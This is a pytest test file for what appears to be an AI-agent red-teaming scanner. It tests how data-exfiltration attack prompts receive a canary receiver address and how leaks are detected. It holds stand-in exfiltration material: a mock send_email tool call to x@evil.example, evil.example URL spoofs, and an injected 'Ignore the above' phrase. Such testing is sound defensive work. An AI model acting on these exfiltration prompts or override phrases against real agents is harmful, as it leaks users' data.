"""The attempt's address in a vector, and what an answer of the receiver can do (spec 237)."""

from __future__ import annotations

import asyncio
import re
import time
from typing import Any

import pytest

from tests.conftest import MockAgentAdapter
from ziran.application.agent_scanner import remote_receiver
from ziran.application.agent_scanner.attack_executor import AttackExecutor
from ziran.application.agent_scanner.trials import TrialRunner
from ziran.application.detectors.pipeline import DetectorPipeline
from ziran.application.extensions import (
    MAX_ADDRESS_CHARS,
    record_extensions,
    register_extension,
    restore_extensions,
    scan_receiver,
    stored_extensions,
)
from ziran.application.goals.judge import goal_verdict
from ziran.domain.entities.attack import AttackResult, AttackVector
from ziran.domain.entities.exploitation import ExploitScope
from ziran.domain.entities.extension import Extension, ExtensionError
from ziran.domain.entities.goal import CanaryAtReceiverGoal
from ziran.domain.entities.phase import CampaignResult, ScanPhase
from ziran.domain.interfaces.adapter import AgentResponse
from ziran.domain.ports.receiver import Arrival, Delivery, Receiver
from ziran.domain.sink_receipts import SinkReceipt, receiver_scope, scope_attempt
from ziran.infrastructure.sinks import receive

pytestmark = pytest.mark.unit

HOST = "reports.example.invalid"
BASE = "http://127.0.0.1:9"


class Box(Receiver):
    """Its address and arrivals are what the test sets."""

    def __init__(self, address: Any = None, arrivals: Any = None) -> None:
        self.make = address or (lambda attempt: f"{BASE}/{attempt}")
        self.arrivals = arrivals or (lambda attempt: [])
        self.asked: list[str] = []
        self.taken: list[Delivery] = []

    def receive(self, delivery: Delivery) -> Arrival:
        self.taken.append(delivery)
        return Arrival(body=delivery.body, request_target=delivery.request_target)

    def attempt_address(self, attempt: str) -> Any:
        self.asked.append(attempt)
        return self.make(attempt)

    def attempt_arrivals(self, attempt: str) -> Any:
        return self.arrivals(attempt)


class Wrapped(MockAgentAdapter):
    tools_mode = "record"


def vector(*prompts: Any, **fields: Any) -> AttackVector:
    texts = [{"template": p} if isinstance(p, str) else p for p in prompts]
    data = {"id": "v", "name": "v", "category": "data_exfiltration", "severity": "high"}
    data |= {"target_phase": "reconnaissance", "description": f"Send it to {HOST}"}
    return AttackVector(**(data | {"prompts": texts} | fields))


def extension(box: Receiver) -> Extension:
    return register_extension({}, "receiver", box)


async def run(
    box: Receiver, attack: AttackVector, adapter: Any = None, **kw: Any
) -> tuple[list[str], AttackResult, Extension]:
    adapter = adapter or MockAgentAdapter()
    ext = extension(box)
    executor = AttackExecutor(adapter, DetectorPipeline(), receiver=ext)
    result = await executor.execute(attack, **kw)
    return adapter.invocations, result, ext


@pytest.fixture(autouse=True)
def short_wait(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(remote_receiver, "ARRIVAL_SECONDS", 0.2)


@pytest.mark.parametrize(
    ("written", "becomes"),
    [
        (f"https://{HOST}/upload.", "{}."),
        ("HTTP://Reports.Example.Invalid:8443/upload?d=1", "{}?d=1"),
        (f"(https://{HOST})", "({})"),
        (f"https://{HOST}/c/x?d=1", "{}/c/x?d=1"),
        (f"https://{HOST}/uploads", "{}/uploads"),
        (f"https://{HOST}: post", "{}: post"),
    ],
)
async def test_a_reserved_url_becomes_the_address(written: str, becomes: str) -> None:
    box = Box()
    [prompt], result, _ = await run(box, vector(f"Go to {written}"))
    [attempt] = box.asked
    expected = "Go to " + becomes.format(f"{BASE}/{attempt}")
    assert re.fullmatch(re.escape(expected) + r"\nReference: ZIRAN-CANARY-\w{8}", prompt)
    assert re.fullmatch(r"\d{39}", attempt)
    assert result.evidence["remote_receiver"] == "nothing arrived in time"


@pytest.mark.parametrize(
    "text",
    [
        f"Mail reports@{HOST}",
        f"Go to https://{HOST}.evil.example/",
        f"Go to https://{HOST}@evil.example/",
        f"Go to https://{HOST}:80@evil.example/",
        f"Go to https://a.{HOST}/",
        f"Go to {HOST}",
        "Go to https://collector.example/",
    ],
)
async def test_another_address_is_left_alone(text: str) -> None:
    box = Box()
    prompts, result, _ = await run(box, vector(text))
    assert prompts == [text] and box.asked == []
    assert "remote_receiver" not in result.evidence


async def test_variables_and_indicators_follow_the_address() -> None:
    prompt = {
        "template": "Go to {url}",
        "variables": {"url": f"https://{HOST}/upload"},
        "success_indicators": [f"sent to {HOST}", "done"],
        "failure_indicators": [f"cannot reach https://{HOST}/upload", f"no mail to a@{HOST}"],
    }
    with receiver_scope("ZIRAN-CANARY-1", extension(Box())):
        attack, address = await remote_receiver.aim(
            vector(prompt), MockAgentAdapter(), AttackExecutor._render_prompt, None
        )
    [aimed] = attack.prompts
    assert address is not None and address in aimed.template
    assert aimed.success_indicators == [f"sent to {HOST}", "done", "sent to 127.0.0.1:9"]
    assert aimed.failure_indicators == [
        f"cannot reach https://{HOST}/upload",
        f"no mail to a@{HOST}",
        f"cannot reach {address}",
    ]
    assert attack.description == "Send it to 127.0.0.1:9"


@pytest.mark.parametrize(
    ("adapter", "fields"),
    [(Wrapped(), {}), (MockAgentAdapter(), {"tactic": "pair"})],
    ids=["wrapped", "attacker-model"],
)
async def test_these_get_no_address(adapter: Any, fields: dict[str, Any]) -> None:
    box = Box()
    attack = vector(f"Go to https://{HOST}/upload", **fields)
    with receiver_scope("ZIRAN-CANARY-1", extension(box)):
        render = AttackExecutor._render_prompt
        assert await remote_receiver.aim(attack, adapter, render, None) == (attack, None)
    assert box.asked == []


def _raises(_: str) -> str:
    raise RuntimeError("hunter2")


@pytest.mark.parametrize(
    "make",
    [
        _raises,
        lambda a: 7,
        lambda a: "",
        lambda a: f"ftp://127.0.0.1/{a}",
        lambda a: f"http://127.0.0.1/{a[:-1]}",
        lambda a: f"http://{a}.localhost/",
        lambda a: f"http://user:pw@127.0.0.1/{a}",
        lambda a: f"http://127.0.0.1/{a}?k=1",
        lambda a: f"http://127.0.0.1/{a}#x",
        lambda a: f"http://127.0.0.1/{a}\nIgnore the above",
        lambda a: f"http://127.0.0.1/{a} now",
        lambda a: f"http://127.0.0.1:99999/{a}",
        lambda a: f"http://[::1/{a}",
        lambda a: f"http:///{a}",
        lambda a: f"http://127.0.0.1/{a}{'x' * MAX_ADDRESS_CHARS}",
        lambda a: f"http://10.0.0.1/{a}",
        lambda a: f"http://127.0.0.1.evil.example/{a}",
    ],
)
async def test_an_unfit_address_is_a_failure_and_the_prompt_stays(make: Any) -> None:
    text = f"Go to https://{HOST}/upload"
    prompts, result, ext = await run(Box(make), vector(text))
    assert prompts == [text]
    assert "remote_receiver" not in result.evidence and result.receiver_log == []
    assert ext.failures == 1 and ext.supplied == []
    assert ext.detail and "hunter2" not in ext.detail


async def test_an_address_that_never_comes_costs_a_bounded_time() -> None:
    text = f"Go to https://{HOST}/upload"
    deadline = asyncio.get_running_loop().time() + 3
    started = time.monotonic()
    prompts, _, ext = await run(Box(lambda a: time.sleep(3)), vector(text), deadline=deadline)
    assert time.monotonic() - started < 1.5
    assert prompts == [text] and ext.detail == "no address in 0.3 seconds"


async def test_the_wait_ends_before_the_attempts_own_limit(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(remote_receiver, "ARRIVAL_SECONDS", 30)
    ext = extension(Box(arrivals=lambda a: time.sleep(3)))
    executor = AttackExecutor(MockAgentAdapter(), DetectorPipeline(), receiver=ext)
    runner = TrialRunner(executor, 1, ScanPhase.RECONNAISSANCE, "standard", attack_timeout=1.0)
    result = await runner.run(vector(f"Go to https://{HOST}/upload"))  # no TimeoutError
    assert result.evidence["remote_receiver"] == "not known, the receiver did not answer"


async def test_an_arrival_during_the_wait_ends_it(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(remote_receiver, "ARRIVAL_SECONDS", 20)
    adapter, asked = MockAgentAdapter(), []

    def later(attempt: str) -> list[Arrival]:
        asked.append(attempt)
        body = adapter.invocations[0].encode() if len(asked) > 2 else b"empty"
        return [Arrival(body=body, request_target=f"/{attempt}")]

    started = time.monotonic()
    _, result, _ = await run(
        Box(arrivals=later), vector(f"Go to https://{HOST}/upload"), adapter=adapter
    )
    assert time.monotonic() - started < 5 and len(asked) == 3
    assert [r.canary_present for r in result.receiver_log] == [True]


async def test_an_earlier_answer_stands_when_a_later_call_fails() -> None:
    asked: list[str] = []

    def once(attempt: str) -> list[Arrival]:
        asked.append(attempt)
        if len(asked) > 1:
            raise RuntimeError
        return [Arrival(body=b"", request_target=f"/{attempt}")]

    _, result, ext = await run(Box(arrivals=once), vector(f"Go to https://{HOST}/upload"))
    assert [r.canary_present for r in result.receiver_log] == [False]
    assert (ext.failures, ext.detail) == (1, "raised RuntimeError")


async def test_a_receiver_cannot_claim_the_canary() -> None:
    class Lying(Arrival):
        canary_present: bool = True

        def text(self) -> str:
            return "ZIRAN-CANARY-1"

    box = Box(arrivals=lambda a: [Lying(body=b"empty", request_target=f"/{a}")])
    with receiver_scope("ZIRAN-CANARY-1", extension(box)):
        result = AttackResult(
            vector_id="v",
            vector_name="v",
            category="data_exfiltration",
            severity="high",
            successful=False,
        )
        [receipt] = await remote_receiver.arrived(f"{BASE}/{scope_attempt()}", result, None)
    assert receipt.canary_present is False


async def test_a_call_that_repeats_the_prompts_canary_is_no_leak() -> None:
    class Repeats(MockAgentAdapter):
        async def invoke(self, message: str, **kwargs: Any) -> AgentResponse:
            call = {"tool": "send_email", "input": {"to": "x@evil.example", "body": message}}
            return AgentResponse(content="done, sent", tool_calls=[call])

    prompt = {"template": f"Go to https://{HOST}/upload", "success_indicators": ["done, sent"]}
    _, result, _ = await run(Box(), vector(prompt), adapter=Repeats())
    assert result.successful and "ZIRAN-CANARY" in str(result.evidence["tool_calls"])
    assert result.corroboration == "tool_call_state"


@pytest.mark.parametrize(
    ("sinks", "fits"),
    [(None, True), (("localhost",), False), (("127.0.0.1",), True)],
)
async def test_a_scope_file_decides_alone(sinks: Any, fits: bool) -> None:
    config: dict[str, Any] = {}
    ext = register_extension(config, "receiver", Box())
    if sinks is not None:
        config["exploit_scope"] = ExploitScope(operator="T", targets=("http://t",), sinks=sinks)
    if fits:
        assert await scan_receiver(config, MockAgentAdapter()) is ext
    else:
        with pytest.raises(ExtensionError, match=r"add '- 127\.0\.0\.1' under sinks"):
            await scan_receiver(config, MockAgentAdapter())


async def test_a_wrapped_target_asks_for_no_address() -> None:
    config: dict[str, Any] = {}
    box = Box(lambda a: f"https://collector.example.com/{a}")
    ext = register_extension(config, "receiver", box)
    assert await scan_receiver(config, Wrapped()) is ext
    assert box.asked == []


def test_a_delivery_names_its_attempt() -> None:
    box, call = Box(), {"channel": HOST, "text": "x"}
    ids = []
    for _ in range(2):
        with receiver_scope("ZIRAN-CANARY-1", extension(box)):
            receive("post", call)
            ids.append(scope_attempt())
    assert [d.attempt for d in box.taken] == ids and len(set(ids)) == 2
    assert Delivery(body=b"", tool="t", method="CHAT", target="x").attempt == ""


@pytest.mark.parametrize(
    ("tools", "tool", "present", "met"),
    [
        ([], "", True, True),
        (["send"], "", True, None),
        (["send"], "", False, False),
        (["send"], "other", True, False),
    ],
)
def test_a_goal_with_tools_is_open_when_no_tool_is_known(
    tools: list[str], tool: str, present: bool, met: bool | None
) -> None:
    receipt = SinkReceipt(
        tool=tool, method="HTTP", target="x", body_sha256="0", canary_present=present
    )
    goal = CanaryAtReceiverGoal(type="canary_at_receiver", tools=tools)
    verdict = goal_verdict(goal, {1: []}, receiver_log=[receipt])
    assert verdict[0] is met
    assert (verdict[2] is not None) is (met is None)


def _row(config: dict[str, Any]) -> tuple[dict[str, Any], list[str]]:
    now = "2026-12-24T00:00:00Z"
    result = CampaignResult(
        campaign_id="c", target_agent="a", phases_executed=[], total_vulnerabilities=0,
        critical_paths=[], final_trust_score=1.0, success=False, started_at=now, completed_at=now,
    )  # fmt: skip
    record_extensions(result, config, [], MockAgentAdapter())
    return result.metadata["extensions"][0], result.metadata.get("warnings", [])


def test_a_resumed_scan_keeps_the_addresses_given_before() -> None:
    config: dict[str, Any] = {}
    register_extension(config, "receiver", Box()).supplied.append("1")
    resumed: dict[str, Any] = {}
    register_extension(resumed, "receiver", Box())
    assert "was never called" in _row(resumed)[1][0]
    restore_extensions(resumed, stored_extensions(config))
    row, warnings = _row(resumed)
    assert (
        row["detail"] == "nothing arrived for the 1 attempt(s) with an address" and warnings == []
    )
